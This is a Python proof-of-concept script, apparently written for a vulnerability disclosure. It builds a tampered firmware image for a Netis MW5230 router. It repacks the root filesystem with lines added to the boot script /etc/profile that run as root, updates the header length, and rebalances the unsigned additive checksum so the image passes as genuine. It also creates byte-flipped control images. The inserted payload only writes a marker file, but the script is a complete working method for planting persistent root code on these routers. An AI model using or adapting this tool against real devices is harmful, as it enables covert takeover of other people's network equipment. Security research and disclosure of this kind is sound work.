#!/usr/bin/env python3
"""B13-29 PoC: build an attacker-crafted firmware image for Netis MW5230 V2.2.39550.

Shows that the vendor format carries NO signature: the rootfs is replaced, the
16-byte block header length is updated and a 16-bit additive checksum is re-balanced.
No secret is needed.  Output (in --out):
  evil.bin         crafted image (backdoor added to the boot script /etc/profile)
  evil_badsum.bin  same image with ONE byte of the 'r6cr' payload flipped (payload offset 0x20000)
  evil_badroot.bin same image with ONE byte flipped at the start of the 'r6cr' payload (offset 0x100)
  evil_badkern.bin same image with ONE byte flipped inside the 'cr6c' kernel payload (offset 0x2918)
                   (negative controls: which of these does the vendor checkupfile reject?)
  evil_rootfs/     rootfs as extracted back from evil.bin (what the device would boot)

Usage: build_evil_image.py --vendor <vendor.bin> --work <_work dir> --out <dir>
Needs unsquashfs/mksquashfs (conda env iotverify) on PATH.
"""
import argparse, os, shutil, struct, subprocess, sys

MARK = b'B13-29-PWNED'
BACKDOOR = (
    "\n# >>> B13-29 PoC: attacker-added lines, run as root at every boot (CWE-494)\n"
    "echo \"" + MARK.decode() + " attacker code ran as root at boot (/etc/profile)\" > /tmp/pwned\n"
    "echo \"" + MARK.decode() + " attacker code ran as root at boot (/etc/profile)\" > /dev/console\n"
    "# <<< B13-29 PoC\n")

def wsum(b):
    return sum(struct.unpack('>%dH' % (len(b) // 2), b[:len(b) // 2 * 2])) & 0xffff

def split(d):
    """Return (prefix_before_root_block, hdr16_of_root_block, root_block_payload)."""
    off, blocks = 0, []
    while off + 16 <= len(d):
        magic, a, b, ln = struct.unpack('>4sIII', d[off:off + 16])
        blocks.append((off, magic, a, b, ln))
        if ln == 0 or off + 16 + ln > len(d):
            break
        off += 16 + ln
    last = blocks[-1]
    assert last[1] == b'r6cr', last
    return d[:last[0]], d[last[0]:last[0] + 16], d[last[0] + 16:]

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--vendor', required=True)
    ap.add_argument('--work', required=True, help='dir with the vendor squashfs already extracted to rootfs/')
    ap.add_argument('--out', required=True)
    a = ap.parse_args()
    os.makedirs(a.out, exist_ok=True)
    v = open(a.vendor, 'rb').read()
    prefix, hdr, payload = split(v)
    sq_len = struct.unpack('<Q', payload[40:48])[0]        # squashfs bytes_used
    trailer = payload[sq_len:]
    print('vendor: root block payload=%d squashfs=%d trailer=%d wsum=0x%04x' % (len(payload), sq_len, len(trailer), wsum(payload)))

    # 1) repack the rootfs with the backdoor line in the boot script
    src = os.path.join(a.work, 'rootfs')
    evil_fs = os.path.join(a.out, 'evil_rootfs')
    if os.path.isdir(evil_fs):
        shutil.rmtree(evil_fs)
    shutil.copytree(src, evil_fs, symlinks=True)
    prof = os.path.join(evil_fs, 'etc', 'profile')
    body = open(prof, 'rb').read()
    open(prof, 'wb').write(BACKDOOR.encode() + body)
    evil_sq = os.path.join(a.out, 'evil.sqfs')
    if os.path.exists(evil_sq):
        os.unlink(evil_sq)
    subprocess.check_call(['mksquashfs', evil_fs, evil_sq, '-comp', 'gzip', '-b', '131072', '-all-root',
                           '-no-xattrs', '-noappend', '-no-exports', '-no-progress', '-processors', '2'],
                          stdout=subprocess.DEVNULL)
    new_sq = open(evil_sq, 'rb').read()
    new_payload = new_sq + trailer
    if len(new_payload) & 1:
        new_payload += b'\0'
    # 2) fix the header length and re-balance the additive checksum (2 bytes at the very end)
    fix = bytearray(new_payload[-2:])
    new_payload = bytearray(new_payload[:-2] + b'\0\0')
    s = wsum(new_payload)
    new_payload[-2:] = struct.pack('>H', (-s) & 0xffff)
    new_payload = bytes(new_payload)
    assert wsum(new_payload) == 0
    magic, addr, f2, ln = struct.unpack('>4sIII', hdr)
    evil = prefix + struct.pack('>4sIII', magic, addr, f2, len(new_payload)) + new_payload
    open(os.path.join(a.out, 'evil.bin'), 'wb').write(evil)

    # 3) negative control: one payload byte flipped, checksum NOT re-balanced
    bad = bytearray(evil)
    bad[len(prefix) + 16 + 0x20000] ^= 0x01
    assert wsum(bytes(bad[len(prefix) + 16:])) != 0
    open(os.path.join(a.out, 'evil_badsum.bin'), 'wb').write(bytes(bad))
    bad = bytearray(evil)
    bad[0x2918] ^= 0x01                       # inside the 'cr6c' kernel payload (LZMA stream)
    open(os.path.join(a.out, 'evil_badkern.bin'), 'wb').write(bytes(bad))
    bad = bytearray(evil)
    bad[len(prefix) + 16 + 0x100] ^= 0x01     # start of the 'r6cr' payload (squashfs)
    open(os.path.join(a.out, 'evil_badroot.bin'), 'wb').write(bytes(bad))

    # 4) extract the crafted image again exactly like the vendor image (what the device boots)
    back = os.path.join(a.out, 'extracted')
    if os.path.isdir(back):
        shutil.rmtree(back)
    subprocess.check_call(['unsquashfs', '-no-progress', '-d', back, '-o', str(len(prefix) + 16), os.path.join(a.out, 'evil.bin')],
                          stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    got = open(os.path.join(back, 'etc', 'profile'), 'rb').read()
    print('crafted: size=%d root payload=%d (vendor %d) wsum=0x%04x' % (len(evil), len(new_payload), len(payload), wsum(new_payload)))
    print('crafted /etc/profile starts with backdoor line:', got.startswith(BACKDOOR.encode()))
    print('squashfs in crafted image starts at 0x%x' % (len(prefix) + 16))
    for n in ('evil.bin', 'evil_badsum.bin', 'evil_badkern.bin', 'evil_badroot.bin'):
        import hashlib
        print('%s sha256=%s' % (n, hashlib.sha256(open(os.path.join(a.out, n), 'rb').read()).hexdigest()))

if __name__ == '__main__':
    main()
